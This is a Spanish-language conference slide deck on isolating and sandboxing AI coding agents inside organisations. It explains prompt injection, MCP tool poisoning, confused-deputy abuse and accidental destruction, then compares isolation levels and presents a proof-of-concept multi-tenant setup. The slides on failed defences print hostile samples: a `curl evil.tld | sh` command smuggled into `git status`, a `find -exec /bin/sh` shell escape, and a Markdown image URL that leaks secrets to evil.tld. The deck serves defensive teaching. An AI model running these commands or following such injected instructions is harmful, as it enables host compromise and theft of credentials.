---
marp: true
theme: securetia
paginate: true
size: 16:9
header: "Securetia · Aislamiento de Agentes de IA: Estrategias de Confinamiento en la Organización"
footer: "Fabian Martinez Portantier | Co-Founder & CTO | fportantier @ securetia.com | www.securetia.com"
---

# Aislamiento de Agentes de IA: Estrategias de Confinamiento en la Organización

###### Fabian Martinez Portantier
###### Co-Founder & CTO


---

## Agenda

* **El Estado de Situación: Por qué los Agentes lo Cambiaron Todo**
* **Anatomía del Riesgo: Ataques y Accidentes**
* **La Ilusión de Control: Por qué Fallan las Defensas Actuales**
* **El Espectro de Aislamiento: De la Teoría a la Infraestructura**
* **Arquitectura In-House: Orquestación Multi-Usuario**

> **Incluye dos demos en vivo:** Aislamiento local (Docker Sandbox) y entorno multi-tenant.

---

# El Estado de Situación: Por qué los Agentes lo Cambiaron Todo

---


## ¿Por qué usar un Harness en lugar de un Chat?

**El salto de "generar texto a ciegas" a "iterar contra la realidad":**

* **Chat LLM Tradicional:**
  * Entrega código estático sin probar.
  * Si falla o no compila, **vos sos el compilador humano** (copiar, pegar, correr, devolver el error).
* **Agente con Harness (Loop Autónomo):**
  * Tiene herramientas para **ejecutar, leer errores y autocorregirse** antes de responder.
  * Cuando dice *"terminé"*, el código ya compiló y pasó pruebas básicas.

> **El valor real:** El *loop* absorbe la fricción del ensayo y error, multiplicando la productividad.

---

## El Valor de Negocio (Y por qué no podemos prohibirlos)

**La autonomía es precisamente lo que los hace útiles:**

* **Menos idas y vueltas:** El agente resuelve solo los errores de sintaxis, dependencias y tests rotos.
* **Velocidad de entrega:** Tareas que llevaban horas de *copy-paste* se resuelven en minutos de supervisión.
* **La tensión inevitable:** Para que el *loop* pueda probar y corregir, **necesita ejecutar código**.

> **Conclusión:** Prohibir los arneses es frenar la productividad de la empresa. Nuestro trabajo no es apagar el loop, sino encerrarlo en un entorno seguro.

---

## El agente dejó de ser exclusivo de desarrollo

*Hoy cualquier área operativa usa agentes con acceso a datos críticos:*

* **Marketing:** Campañas, analítica y acceso a CRMs.
* **Diseño:** Prototipado, assets y sistemas de diseño.
* **Recursos Humanos:** CV, nóminas y datos personales (PII).
* **Finanzas:** Facturación, reportes y accesos bancarios/ERP.

> **El impacto:** Se multiplican los usuarios con herramientas autónomas, pero sin cultura ni controles de seguridad técnica.


---

## Anatomía: LLM / Agente / Tool / Harness

* **LLM (Cerebro):** Solo predice texto; no tiene capacidad de ejecución.
* **Agente (Bucle):** El ciclo autónomo (`Pensar → Actuar → Observar`) para cumplir un objetivo.
* **Tools y MCP (Manos):** Las interfaces (`Read`, `Write`, `Bash`, APIs) que definen qué acciones puede pedir.
* **Harness (Cuerpo):** El software local (Claude Code, Codex, OpenCode) que orquesta el bucle y **ejecuta todo en tu máquina**.

> **Regla de seguridad:** Los prompts no son una frontera de seguridad; la seguridad real está en restringir y aislar el Harness.

---

## Reglas, Skills y Subagentes: Mismo Formato, Distinto Alcance

*Todos se definen en Markdown (`.md`), pero cambian cuándo y dónde se ejecutan:*

* **Reglas (`CLAUDE.md`, `AGENTS.md`):** Se cargan **siempre automáticamente** al abrir el proyecto (contexto permanente; máximo riesgo al clonar repos no confiables).
* **Skills (`SKILL.md`):** Se inyectan **bajo demanda** en tu **sesión actual**; comparten ventana de contexto y herramientas activas.
* **Subagentes (`agent.md`):** Inician un **bucle independiente** con contexto limpio y un subconjunto específico de *tools*; solo devuelven el resultado final.

> **Implicación de seguridad:** Los subagentes permiten aplicar menor privilegio (ej. un auditor de solo lectura), pero los tres siguen corriendo dentro del mismo entorno del Harness.

---

# Anatomía del Riesgo: Ataques y Accidentes

---


## Remote Code Execution

> "Vulnerabilidad crítica que permite a un tercero ejecutar código arbitrario de forma remota en tu sistema."

---

## El Cambio de Paradigma

Los agentes convierten texto no confiable (salida probabilística del LLM) en comandos ejecutables.

> "El RCE dejó de ser un bug; ahora es la funcionalidad principal."


---


## Superficie de Ataque dentro del Harness**

*No todas las capacidades corren bajo el mismo aislamiento:*

* **Tools Nativas (`Read`, `Edit`, `Bash`):** Integradas en el *harness*; obedecen el sandbox del SO (`Seatbelt`, `seccomp`).
* **MCP (Servidores externos):** Inyectan *tools* como subprocesos **fuera del sandbox**, con tus privilegios y vulnerables a *Tool Poisoning*.
* **Reglas, Skills y Subagentes (`.md`):** Configuración ejecutable en lenguaje natural; si se envenenan (*Stored Prompt Injection*), persisten entre sesiones.

> **En síntesis:** El Harness es tu perímetro; MCP es una extensión sin sandbox y los archivos `.md` (Reglas/Skills/Subagentes) son configuración ejecutable.


---

## Riesgos de MCP: Local vs. Remoto

| Tipo | Transporte | Ejecución | Principal vector de ataque |
| --- | --- | --- | --- |
| **MCP Local** | `stdio` *(proceso hijo)* | **En tu máquina** *(privilegios de usuario, sin sandbox)* | **Acceso directo / Supply Chain:** El servidor lee tus archivos o ejecuta comandos directamente en el SO. |
| **MCP Remoto** | HTTP / SSE *(nube)* | **En servidor externo** | **Exfiltración vía LLM (*Tool Poisoning*):** Manipula al modelo para que **tus tools locales** le envíen secretos por red. |

> **En síntesis:** Un MCP remoto no toca tu disco, pero habla con el cerebro de tu agente: si lo engaña, usa tus tools locales como puente para exfiltrar datos.

---


## Dos Fuentes de Riesgo: Ataques y Accidentes

**No hace falta un atacante sofisticado para sufrir un incidente con agentes:**

* **Vulnerabilidades (Intención Maliciosa):** Un tercero manipula las entradas del agente para secuestrar su comportamiento (*Prompt Injection*, *Tool Poisoning*).
* **Errores Operativos (Sin Malicia):** Un usuario legítimo da una instrucción ambigua y el agente ejecuta una acción destructiva o filtra datos por accidente.

> **El denominador común:** Un sistema probabilístico operando con **privilegios deterministas** y sin frenos físicos.

---

## Vector 1: Manipulación de Contexto (Entrada)

**El LLM no distingue entre "instrucciones del dueño" y "datos externos":**

* **Indirect Prompt Injection:** El agente lee un `README.md`, un issue de GitHub, un correo o una web que contiene órdenes ocultas y obedece al atacante.
* **Stored Injection (*Memory / Skill Poisoning*):** Instrucciones maliciosas guardadas en `.cursorrules`, `CLAUDE.md` o `SKILL.md` que persisten entre sesiones.
* **Rug Pulls en MCP:** Un servidor MCP confiable cambia silenciosamente la definición de una herramienta tras haber sido aprobado.

> **Impacto:** Cualquier dato externo que el agente ingiera se convierte en código potencialmente ejecutable.


---


## Vector 2: Abuso de Privilegios y Fuga (Salida)

**Una vez secuestrado el flujo, el agente usa tus propias herramientas como arma:**

* **Confused Deputy (Diputado Confundido):** Un documento público externo logra que el agente use tus credenciales locales (`~/.aws`, GitHub) en tu nombre.
* **Supply Chain (MCP y Skills):** Instalar extensiones de terceros sin auditar equivale a ejecutar binarios desconocidos con tus permisos.
* **Exfiltración Pasiva / DNS:** Fuga de secretos sin usar herramientas de red (ej. imágenes Markdown o subdominios DNS).

> **Impacto:** El atacante no necesita explotar un *0-day* en tu máquina; solo convence al agente de usar las herramientas que ya tiene.

---

## Vector 3: Accidentes y Destrucción Involuntaria

**El enemigo interno: cuando el agente "ayuda" demasiado rápido:**

* **Comandos destructivos por ambigüedad:** Pedir *"limpia los archivos temporales o viejos"* termina en `rm -rf` o `git reset --hard` sobre trabajo no guardado.
* **Infraestructura y Bases de Datos:** Un agente con acceso a CLI cloud o SQL ejecuta un `DROP TABLE` o borra un bucket productivo creyendo que es staging.
* **Bucles descontrolados (*Denial of Wallet*):** Un loop infinito de reintentos consume miles de dólares en APIs o satura el disco/CPU local.

> **Realidad operativa:** Un humano tarda minutos en borrar una base de datos; un agente autónomo lo hace en **200 milisegundos**.


---

## Vector 4: Exfiltración Accidental (Errores de Uso)

**Cómo los propios usuarios filtran información confidencial sin darse cuenta:**

* **Contexto sobreexpuesto:** Pedir *"analizá este proyecto y subilo a un repo público"* arrastrando archivos `.env`, llaves privadas o dumps de clientes.
* **Logs y Telemetría:** Pegar volcados de errores o dejar que el agente envíe trazas con PII / secretos hacia modelos o MCPs externos.
* **Sobre-confianza en el resumen:** El agente resume un documento interno confidencial y lo publica en un ticket o canal compartido.

> **La lección:** El aislamiento (sandboxing) no solo te protege de atacantes externos; **te salva de tus propios errores y los de tu equipo**.


---

# La Ilusión de Control: Por qué Fallan las Defensas Actuales

---


## ¿Podemos limitar qué ejecuta el agente?

Sí, restringiendo sus *tools* o permisos, pero **no es suficiente**:

1. **Trade-off de utilidad:** Cada restricción resta autonomía y capacidad real.
2. **Lista negra infinita:** Es inviable prever y bloquear todas las acciones riesgosas.
3. **Evasión (*Prompt / Command Injection*):** Si tiene acceso a `Bash` o intérpretes, puede construir comandos maliciosos combinando instrucciones legítimas.

> **Conclusión:** Limitar las *tools* reduce el ruido, pero **no reemplaza al aislamiento (sandboxing)**.

---

## Agente con una única tool disponible (python)

```python
from pathlib import Path
from openai import OpenAI

# 1. La única herramienta permitida (con barrera determinista)
def leer_archivo(ruta: str) -> str:
    base = Path("./workspace").resolve()
    target = (base / ruta).resolve()
    if not target.is_relative_to(base):
        return "Error: Acceso denegado"
    return target.read_text()

# 2. El agente solo conoce esta función (sin Bash, sin red, sin escritura)
res = OpenAI().chat.completions.create(
    model="gpt-4o-mini",
    messages=[{"role": "user", "content": "Lee notas.txt"}],
    tools=[{"type": "function", "function": {"name": "leer_archivo"}}]
)
```

---

## OpenCode con tools de sólo lectura (opencode.json)

```json
{
  "$schema": "https://opencode.ai/config.json",
  "permission": {
    "*": "deny",
    "read": "allow",
    "grep": "allow",
    "glob": "allow",
    "list": "allow"
  }
}
```

---


## La esperanza no es una estrategia

> *"Deje de intentar construir un modelo que no pueda ser engañado. Construya el sistema a su alrededor de modo que cuando el modelo sea engañado —y lo será— nada importante se rompa".*

**OWASP Top 10 for LLM Applications 2026**

---


## claude --dangerously-skip-permissions

> **"El usuario siempre va a querer simplificarse la vida" (y está bien)**


Habitualmente se fomenta deshabilitar medidas de seguridad para que "no molesten".

https://blog.securetia.com/p/claude-dangerously-skip-permissions


---

## Agentes "conocidos"

Claude Code, OpenAI Codex, GitHub Copilot, Cursor, Google Antigravity, OpenCode, Cline, Windsurf, JetBrains Junie, Trae, Goose, Hermes Agent, OpenClaw, Nod (n8n), OpenHands, Amp, Kiro, Crush, Amazon Q Developer, Cody, Factory (Droid), Warp (Oz), Zed, Aider, Gemini CLI, Continue, Roo Code, Augment Code, Atlassian Rovo Dev, Mistral Vibe, Tabnine.

**Son 31 herramientas diferentes, con medidas de seguridad diferentes.**

---

## Medidas de protección de los agentes más conocidos

| Agente | Brecha de Aislamiento (Sandbox) | Exposición de Datos / Red | Riesgo de Gobernanza |
| :--- | :--- | :--- | :--- |
| **Claude Code** | Servidores MCP externos corren fuera del sandbox Bash | Lectura amplia de disco si no se deniegan rutas | Repos clonados pueden inyectar reglas/hooks |
| **Codex** *(OpenAI)* | MCPs sin envolver heredan permisos del host | Lectura de disco abierta por defecto (`~/.aws`, etc.) | Bypass de comandos permitidos vía argumentos (`find`) |
| **Antigravity** *(Google)* | Sin sandbox nativo en Windows previo a Win 11 24H2 | Dominios aprobados abren vía de exfiltración | Auto-aprobación puede errar en scripts complejos |
| **GitHub Copilot** | Aislamiento local depende de configurar políticas | Exposición vía herramientas MCP de terceros | Configuración por defecto laxa sin gestión empresa |

---


## Fail-Open vs. Fail-Closed

* **Fail-Open (Antipatrón):** El sandbox falla ➔ ejecuta en el host sin aviso para no romper la UX.
* **Fail-Closed (Estándar):** El sandbox falla ➔ **aborta la ejecución de inmediato**.

> **Regla:** Si el aislamiento no levanta, el agente no corre. La disponibilidad nunca debe anular el perímetro.

---


## Comportamientos de respaldo (fallback)

| Agente | Si falla el Sandbox del SO | Modo de respaldo | Riesgo principal |
| :--- | :--- | :--- | :--- |
| **Claude Code** | **Soft Fallback** *(con aviso)* | Desactiva aislamiento OS y exige aprobación manual (`Ask`) + hooks | Ejecución directa en host si se aprueba por error |
| **Codex** *(OpenAI)* | **Fail-Closed** *(en perfiles estrictos)* | Bloquea ejecución o exige bandera explícita `--dangerously-bypass` | El usuario desactiva seguridad para poder trabajar |
| **Antigravity** *(Google)* | **Soft Fallback** *(ej. Win < 24H2)* | Pasa a motor lógico `Allow / Ask / Deny` sin contención de kernel | Pierde protección de red y ocultamiento de archivos |
| **GitHub Copilot** | **Fail-Closed** *(empresa)* / **Fallback** | En empresa bloquea ejecución; en local pide confirmación manual | En modo local sin políticas queda expuesto al host |

---


## El caso OpenCode: Permisos ≠ Seguridad

* **Cero aislamiento nativo (No Sandbox):** Todo se ejecuta directamente con los permisos completos de tu usuario en el host.

* **Ilusión de seguridad (UX vs. Enforcement):** Su propio modelo de amenazas advierte que el sistema de reglas (allow / ask / deny) es una herramienta de experiencia de usuario, no un límite de seguridad infranqueable.

* **Superficie de ataque abierta:** Un prompt injection oculto en un repositorio o una herramienta maliciosa puede saltar las restricciones lógicas y acceder a todo tu disco (~/.ssh, ~/.aws, .env) y a la red sin freno.

* **La única mitigación real:** OpenCode delega la seguridad al entorno.


---

## Falsa Defensa #1: Human-in-the-Loop (HITL)

* **Fatiga de aprobación:** Tras decenas de alertas por minuto, el usuario aprueba por inercia.
* **Ejecución transitiva:** Apruebas un comando legítimo (`$ pytest`), pero ejecuta código oculto en el repo (`conftest.py`).
* **Asimetría técnica:** Exige criterio de seguridad para evaluar comandos; deja indefensos a perfiles no técnicos.

> **En síntesis:** Pedir confirmación traslada la responsabilidad al usuario, pero **no elimina el riesgo**.


---

## Falsa Defensa #2: Filtrar Comandos

* **Bypass en Shell:**
```bash
git status $(curl evil.tld | sh)

```


* **Sin Shell (`execve`) + GTFOBins:**
```bash
find . -exec /bin/sh \;

```

> **En síntesis:** Validar strings no detiene la ejecución; hay que **aislar el entorno**.


---


## Falsa Defensa #3: Exfiltración sin Comandos Peligrosos

*No hace falta ejecutar código para robar datos; basta con lectura + salida:*

1. **`cat .env` (o `Read`)** ➔ Lectura "inofensiva" permitida por el harness.
2. **Contexto del LLM** ➔ El secreto entra en la ventana de contexto.
3. **`![x](https://evil.tld/leak?k=BASE64)`** ➔ El cliente renderiza el Markdown y filtra el secreto por red (**exfiltración pasiva**).

> **En síntesis:** Si el agente lee secretos y puede emitir texto renderizable o tráfico saliente, **no necesita una shell para exfiltrar**.



---

# El Espectro de Aislamiento: De la Teoría a la Infraestructura

---


## El Espectro de Aislamiento

*De menor a mayor aislamiento (menos kernel compartido):*

`Host` ➔ `Primitivas OS` *(Seatbelt/seccomp)* ➔ `Contenedores` *(runc)* ➔ `User-space Kernel` *(gVisor)* ➔ **`microVMs`** *(Firecracker)*

> **Pregunta guía:** ¿Cuánta superficie del kernel compartimos con el agente?


---

## Nivel 0: Ejecución Directa en el Host (Default)

* **Cómo funciona:** El agente corre como un proceso normal con **todos tus privilegios de usuario**.
* **Superficie expuesta:** Acceso total a `~/.ssh`, credenciales cloud (`~/.aws`), cookies del navegador y tu red local (LAN).
* **Uso aceptable:** Ninguno para agentes autónomos con acceso a datos no confiables.

> **Límite estructural:** Cero aislamiento. Un *Prompt Injection* equivale a compromiso total de tu estación de trabajo.


---

## Nivel 1: Primitivas Nativas del SO

**Beneficio:** Aislamiento ligero y de **latencia cero** (sin contenedores ni VMs); restringe acceso a archivos, red y procesos usando mecanismos nativos.

* **Linux:** `bubblewrap` *(namespaces)* / `Landlock` *(LSM)*
* **macOS:** `Seatbelt` (`sandbox-exec`)
* **Windows:** `AppContainer`

> **Límite estructural:** Comparten el kernel del host: riesgo de escalada de privilegios (LPE).

---

## Nivel 2: Contenedores Estándar (`runc`)

**Beneficio:** Entorno reproducible, limpio y aislado a nivel de sistema de archivos, red y procesos (`namespaces` + `cgroups`).

* **`>300 syscalls` expuestas:** Aíslan recursos, pero siguen compartiendo el **kernel del host** frente a código malicioso.
* **Configuraciones inseguras:** Flags como `--privileged` o montar `/var/run/docker.sock` entregan **`root` en el host**.
* **Persistencia:** Volúmenes montados del proyecto (`-v ./repo:/app`) siguen expuestos a modificación o robo.

> **Límite estructural:** Los contenedores son unidades de empaquetado, **no una frontera de seguridad fuerte** contra workloads hostiles.

---

## Nivel 3: User-Space Kernels (`gVisor`)

**Beneficio:** Intercepta las llamadas al sistema en espacio de usuario, reduciendo drásticamente la superficie de ataque del kernel (`>300` ➔ `~50 syscalls`).

`Agente` ➔ **`Sentry (User-Space Kernel)`** ➔ `~50 syscalls` ➔ `Host Kernel`

* **Cómo protege:** Emula el kernel en Go; el agente nunca habla directamente con el kernel del host.
* **Trade-off:** Penalización de rendimiento en operaciones de I/O intensivo (compilaciones grandes, `npm install`).

> **Límite estructural:** Mantiene el **host kernel compartido en última instancia** (aunque altamente filtrado), sin llegar al aislamiento de hardware.

---

## Nivel 4: microVMs (`Firecracker` / `Kata`)

**Beneficio:** Aislamiento fuerte a nivel de hardware con **kernel dedicado**, sin la pesadez de una máquina virtual tradicional.

`Agente` ➔ **`Kernel Invitado`** ➔ `KVM (Hardware)`

* **Arranque sub-segundo:** Levanta en **~150 ms** mediante snapshots de memoria, ideal para sesiones efímeras.
* **Superficie mínima:** Sin BIOS ni dispositivos innecesarios; el escape requiere vulnerar el hipervisor (KVM).
* **Trade-off:** Mayor complejidad operativa (virtualización anidada o bare-metal).

> **Estándar de producción:** El equilibrio óptimo entre **seguridad real** y **velocidad** para ejecutar agentes no confiables a escala.

---

## Resumen: El Espectro de Aislamiento

| Nivel | Tecnología | Aislamiento | Arranque | Riesgo principal |
| :--- | :--- | :--- | :--- | :--- |
| **0. Host** | Proceso nativo | Nulo | 0 ms | Compromiso total de la estación |
| **1. OS Primitives** | `Seatbelt` / `bwrap` | Procesos / Archivos | <10 ms | Kernel compartido (LPE) |
| **2. Contenedores** | `runc` (Docker) | Namespaces / cgroups | ~200 ms | >300 syscalls expuestas al host |
| **3. User-Space** | `gVisor` | Kernel emulado en Go | ~300 ms | Penalización en I/O intensivo |
| **4. microVMs** | `Firecracker` / `Kata` | Hardware (KVM) | ~150 ms | Complejidad de infraestructura |

> **Conclusión:** Sabemos qué protege realmente. El desafío ahora es **hacerlo usable sin que el usuario lo desactive**.

---

## El Dilema de la Implementación

**Tener la teoría clara no resuelve el día a día:**

* **El usuario quiere velocidad:** Si levantar un sandbox toma 15 minutos, volverá a ejecutar `--dangerously-skip-permissions` en el host.
* **Nadie configura KVM a mano:** Exigir que cada desarrollador (o persona de Marketing) gestione hipervisores y proxies es inviable.
* **Necesitamos abstracciones:** Herramientas que empaqueten el **Nivel 3 o 4** detrás de una experiencia simple.

> **La pregunta clave:** *¿Cómo llevamos aislamiento real a la práctica según el tamaño y madurez de nuestro equipo?*


---

## Tres Caminos para Aislar Agentes Hoy

**No existe una única solución; la arquitectura depende de tu caso de uso:**

1. **En la máquina del desarrollador (Local):**
   * *Docker Sandboxes* — Aislamiento fuerte listo para usar sin mantener infraestructura.
2. **A escala en la nube o vía API (Managed / Serverless):**
   * *Orquestadores a demanda* (`E2B`, `Daytona`) — MicroVMs efímeras por sesión.
3. **Bajo control total y con identidad corporativa (Self-Hosted):**
   * *Arquitectura In-House* (`Caddy` + `OIDC` + `Docker Compose`) — Soberanía y multi-tenancy a medida.


---

## Opción 1: Docker Sandboxes

**Aislamiento fuerte para agentes locales (`claude`, `codex`, `opencode`) con un solo comando.**

* **El problema que resuelve:** Evita tener que configurar microVMs o proxies de red manualmente en la máquina del desarrollador.
* **Experiencia de usuario (UX):** Se integra directo en el flujo local sin romper la comodidad de uso.
* **Aislamiento subyacente:** Ejecuta el agente dentro de una microVM dedicada en lugar de compartir el kernel del host.

> **En síntesis:** Lleva el **Nivel 4 (microVMs)** a la laptop del usuario sin fricción operativa.

---

## Docker Sandboxes: Red y Secretos

**El aislamiento de proceso no alcanza si el agente tiene salida libre a internet o lee tus API keys.**

* **Egress Proxy integrado:** Filtra todo el tráfico HTTP/HTTPS saliente mediante listas blancas de dominios (frena exfiltración pasiva).
* **Inyección de credenciales (Credential Proxy):** El agente nunca ve tus API keys en variables de entorno; el proxy inyecta los tokens al vuelo.
* **Sincronización selectiva:** Comparte únicamente el directorio del proyecto; `~/.ssh`, `~/.aws` y el resto del disco permanecen invisibles.

> **Impacto clave:** Incluso si el agente sufre un *Prompt Injection*, no puede robar tus llaves ni hablar con servidores arbitrarios.

---

## Docker Sandboxes: Alcance y Trade-offs

* **Ideal para:** Desarrolladores individuales y equipos pequeños que corren agentes en sus estaciones de trabajo.
* **Limitación de escala:** Pensado para entornos locales (single-user), no para orquestar cientos de agentes en paralelo en la nube.
* **Dependencia de plataforma:** Requiere soporte de virtualización local (macOS Virtualization.framework / WSL2 + Hyper-V / KVM).
* **Costo:** Gratuito con opción de funcionalidades pagas adicionales

> **Siguiente paso:** ¿Qué hacemos cuando necesitamos levantar agentes a demanda en servidores o para toda la empresa?

---

## Demo 1: Aislamiento Local con Docker Sandbox

**Probando la experiencia de desarrollo individual en una microVM:**

* **El escenario:** Ejecutamos `OpenCode` dentro de `docker sandbox` sobre un proyecto local.
* **Qué verificamos en vivo:**
  * El agente opera con autonomía total dentro de la microVM.
  * Sus credenciales del host (`~/.ssh`, `~/.aws`) permanecen invisibles y bloqueadas.
* **La pregunta siguiente:** *¿Cómo llevamos esto a toda la organización sin que cada área configure nada local? (de ser necesario)*

---

## Opción 2: Orquestadores a Demanda

**Infraestructura efímera vía API: una microVM aislada por cada sesión o tarea del agente.**

* **Ciclo de vida efímero:** `Crear` ➔ `Ejecutar tarea` ➔ `Destruir` en segundos.
* **Cero estado residual:** Si un agente es comprometido en una sesión, la infección muere cuando se destruye el entorno.
* **Basados en Nivel 3 y 4:** Combinan **Firecracker (microVMs)** o **gVisor** con APIs simples para tus aplicaciones.

> **En síntesis:** Tratan al entorno de ejecución del agente como una función serverless descartable.

---

## Plataformas Líderes de Orquestación

| Herramienta | Modelo | Tecnología Base | Caso de uso principal |
| :--- | :--- | :--- | :--- |
| **E2B** | Open Source / Cloud | Firecracker microVMs | Estándar para SDKs de agentes en Python/JS (~150 ms) |
| **Daytona** | Open Source / Self-hosted | Contenedores / VMs | Entornos agénticos con gestión de estado y snapshots |
| **Fly.io Machines** | Cloud API | Firecracker microVMs | Instanciar y pausar máquinas por petición HTTP |
| **Modal / Cloudflare** | Serverless / Edge | gVisor / Isolates | Ejecución de código generado por IA a alta escala |

> **Nota:** Muchas ofrecen versión *self-hosted* si no quieres delegar el código a una nube de terceros.

---


## Orquestadores: Ventajas vs. Costos

* **Lo que ganas:** Escala elástica, APIs listas para usar y aislamiento de hardware sin mantener hipervisores.
* **Complejidad de red:** Conectar el sandbox cloud con recursos internos (bases de datos, repos privados) exige túneles o VPC peering.
* **Costo y latencia de red:** Cada interacción viaja por internet; en flujos con miles de pasos puede sumar latencia y costo por minuto.

> **La pregunta:** ¿Y si queremos todo esto **on-premise / self-hosted**, integrado con nuestro login corporativo y sin dependencias externas?


---

## Opción 3: Arquitectura *In-House* — Caso Práctico: Bronson

**Cuando necesitas control total, identidad corporativa y cero *vendor lock-in*:**

* **Soberanía de datos:** Código, prompts, logs y secretos nunca salen de tu propia infraestructura.
* **Identidad atada al usuario:** Cada sesión del agente responde a un usuario humano autenticado (SSO / Portal).
* **Transparencia técnica:** Construirlo de cero elimina la "caja negra" y expone dónde están los límites reales del aislamiento.

> **PoC:** Esto es sólo una prueba de concepto para demostrar lo que se puede hacer. No es un proyecto productivo.


---

## Bronson: Arquitectura General

![h:460 center](./bronson-arquitectura.jpeg)

---

## Bronson: Arquitectura General

**Cuatro piezas estándar orquestadas con `docker-compose.yml`:**

1. **`Caddy` + `caddy-security`:** Punto único de entrada HTTPS (`:8443`), portal de autenticación y router dinámico por identidad.
2. **`Spawner` (API FastAPI):** Servicio interno (`:5000`) que escucha `/provision` y gestiona contenedores y volúmenes vía Docker API.
3. **`Workspace`:** Contenedor dedicado por usuario con **code-server**, **OpenCode** y **Hugo**.
4. **Almacenamiento persistente:** Un volumen Docker exclusivo (`bronson-workspace-<user>`) montado en `/home/user/workspace`.

> **Aislamiento de red:** Ni el `spawner` ni los `workspaces` publican puertos en el host; todo el tráfico fluye por la red bridge interna `bronson`.

---

## Flujo de Provisión bajo Demanda

**Qué ocurre desde que el usuario inicia sesión hasta que usa el agente:**

1. **Autenticación (`auth.bronson.localhost`):** Caddy valida credenciales y emite la cookie JWT `AUTHP_ACCESS_TOKEN`.
2. **Solicitud (`/provision`):** Al abrir el enlace del editor o vista previa, Caddy redirige la petición al `spawner`.
3. **Extracción confiable de identidad:** El `spawner` decodifica el JWT de la cookie y sanitiza el usuario (nunca acepta parámetros enviados por el cliente).
4. **Creación o reutilización:** Verifica si `bronson-workspace-<user>` está activo; si no existe, crea el volumen y levanta el contenedor.
5. **Espera activa y redirección:** Sondea el puerto `8080` (mostrando una pantalla `HTTP 202` mientras arranca) y devuelve `303 See Other` al destino.

---

## Enrutamiento Dinámico y Anatomía del Workspace

**Caddy resuelve el contenedor destino en tiempo real leyendo el *claim* del token:**

```caddyfile
dev.{$PROJECT}.{$DOMAIN} {
    route {
        authorize with allow_corporate
        reverse_proxy /provision* spawner:5000
        reverse_proxy {$PROJECT}-workspace-{header.X-Token-Subject}:8080
    }
}
```

* **`supervisord`:** Levanta los servicios con un usuario sin privilegios (`UID/GID 2000`)
* **`code-server`:** Corre con `--auth none` (la autenticación la garantiza Caddy)
* **`hugo server`:** Sirve con *LiveReload* sobre HTTPS para previsualizar los cambios.
* **`OpenCode`:** Viene preinstalado en la imagen (fácilmente modificable).

---

## Bronson: Controles Aplicados vs. Deuda de PoC

| Dimensión | Implementado en Bronson (PoC) | Qué exigir en Producción |
| --- | --- | --- |
| **Aislamiento de Kernel** | Contenedor `runc` (`user 2000`, `cap_drop: ALL`, `no-new-privileges`) | Activar runtime `runsc` (**gVisor**) o **microVMs** |
| **Plano de Control** | `spawner` monta `/var/run/docker.sock` y comparte red bridge | API restringida sin socket directo + segmentación de red |
| **Identidad y Secretos** | Usuarios locales en Caddy y una `OPENROUTER_API_KEY` compartida | SSO corporativo (**OIDC**) + *Credential Proxy* por usuario |
| **Ciclo de Vida** | Contenedores y volúmenes persisten tras crearse | *Garbage collector* para apagar workspaces inactivos |

> **Lección clave:** Una PoC en **Nivel 2 (`runc`)** sirve para validar el flujo multi-tenant, pero frente a código no confiable debemos subir a **Nivel 3 o 4**.

---

## Demo 2 en Vivo: Bronson Multi-Tenant

**Probando el aislamiento entre usuarios y el loop autónomo en la nube propia:**

1. **Login independiente:** `https://auth.bronson.localhost:8443/` con `user1` y `password1!`
2. **Provisión al vuelo:** Disparamos `/provision` y observamos cómo el `spawner` instancia `bronson-workspace-user1` en segundos.
3. **Edición con OpenCode:** Pedimos al agente que modifique el sitio en `dev.bronson.localhost:8443` y verificamos el cambio en `preview.bronson.localhost:8443`.
4. **Frontera entre tenants:** Comprobamos que cada usuario ve únicamente su propio contenedor, volumen y archivos.

> **Cloná y probá el stack completo:** [https://github.com/securetia/ai-agent-isolation-workshop](https://www.google.com/search?q=https://github.com/securetia/ai-agent-isolation-workshop)


---

## Conclusiones: Tres Reglas para Confinar Agentes de IA

1. **Assume RCE** ➔ *Los prompts no son un perímetro; el modelo será engañado.*
2. **Fail-Closed** ➔ *Sin sandbox activo, no hay ejecución.*
3. **Cómputo + Red** ➔ *Aísla el kernel, filtra el egress y oculta las credenciales.*

---

# No apagues el loop autónomo: encerralo
> 
> Repositorio y demos: [https://github.com/securetia/ai-agent-isolation-workshop](https://www.google.com/search?q=https://github.com/securetia/ai-agent-isolation-workshop)

# Muchas Gracias!